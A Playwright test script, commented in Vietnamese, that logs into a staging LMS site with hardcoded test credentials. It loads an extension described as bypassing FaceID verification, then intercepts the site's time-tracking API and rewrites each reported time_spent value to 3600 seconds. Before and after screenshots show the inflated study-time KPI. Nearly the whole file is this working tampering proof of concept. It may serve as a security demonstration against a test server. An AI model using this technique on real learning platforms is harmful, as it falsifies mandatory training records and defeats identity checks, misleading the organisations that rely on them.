import { test, chromium } from '@playwright/test';

test('Bằng chứng Hack Hiện Lên Giao Diện (Hack Video Học)', async () => {
  test.setTimeout(180000);

  const extensionPath = 'C:\\Users\\shenl\\Downloads\\extension\\extension';

  console.log('🚀 1. Khởi động trình duyệt + Extension (để bypass FaceID)...');
  const context = await chromium.launchPersistentContext('', {
    headless: false,
    args: [
      `--disable-extensions-except=${extensionPath}`,
      `--load-extension=${extensionPath}`,
      '--use-fake-ui-for-media-stream'
    ]
  });

  const page = context.pages().length > 0 ? context.pages()[0] : await context.newPage();

  console.log('--- Đăng nhập ---');
  await page.goto('https://test-staging.lotuslms.com/user/login');
  await page.waitForSelector('input[placeholder="Enter your login name"]');
  await page.fill('input[placeholder="Enter your login name"]', 'hai_staging');
  await page.fill('input[placeholder="Enter your password"]', '1');
  await page.click('button:has-text("Login")');
  await page.waitForTimeout(5000); 

  console.log('2. Đi tới EP 57280210...');
  await page.goto('https://test-staging.lotuslms.com/student/ep/57280210');
  await page.waitForTimeout(3000);

  // Chụp ảnh TRƯỚC KHI HACK
  await page.screenshot({ path: 'tests/truoc_khi_hack_kpi.png', fullPage: true });
  console.log('📸 Đã chụp ảnh TRƯỚC KHI HACK (tests/truoc_khi_hack_kpi.png)');

  console.log('3. Đi vào khóa "Đạo đức, văn hóa giao thông..." (Khóa này có Video, tính giờ KPI)...');
  const courseLink = page.locator('a', { hasText: /Đạo đức/i }).first();
  if (await courseLink.isVisible()) {
      await courseLink.click();
  }
  await page.waitForTimeout(3000);
  
  console.log('4. Bật chế độ chặn và hack API (Man-In-The-Middle)...');
  let hackedCount = 0;
  
  // Chặn tất cả request gửi thời gian học
  await page.route('**/time-tracking/api/track-time*', async route => {
    const req = route.request();
    if (req.method() === 'POST') {
        const postData = req.postData();
        if (postData && postData.includes('name="time_spent"')) {
            // Sửa thời gian gửi lên thành 3600 giây (1 tiếng) cho mỗi lần hệ thống báo cáo
            const hackedData = postData.replace(/(name="time_spent"[\r\n]+)[0-9.]+/g, '$1' + '3600');
            await route.continue({ postData: hackedData });
            hackedCount++;
            console.log(`😈 ĐÃ HACK THÀNH CÔNG REQUEST THỨ ${hackedCount}: Biến thời gian thành 1 tiếng!`);
        } else {
            await route.continue();
        }
    } else {
        await route.continue();
    }
  });

  const startBtn = page.locator('text="Xem giáo trình"').first();
  if (await startBtn.isVisible()) await startBtn.click();

  console.log('5. Đang trong bài học. Chờ hệ thống gửi API cập nhật tiến độ (khoảng 15-30s)...');
  
  // Đợi cho đến khi hack được ít nhất 1 request hoặc timeout sau 40s
  let waitCount = 0;
  while(hackedCount === 0 && waitCount < 40) {
      await page.waitForTimeout(1000);
      waitCount++;
  }

  // Chờ thêm 5 giây để Backend lưu vào DB
  await page.waitForTimeout(5000);

  console.log('6. Quay lại Dashboard để xem KPI đã được cộng ảo chưa...');
  await page.goto('https://test-staging.lotuslms.com/student/ep/57280210');
  await page.waitForTimeout(5000);

  // Chụp ảnh SAU KHI HACK
  await page.screenshot({ path: 'tests/sau_khi_hack_kpi.png', fullPage: true });
  console.log('📸 Đã chụp ảnh SAU KHI HACK (tests/sau_khi_hack_kpi.png). Mời bạn đối chiếu KPI!');

  await context.close();
});
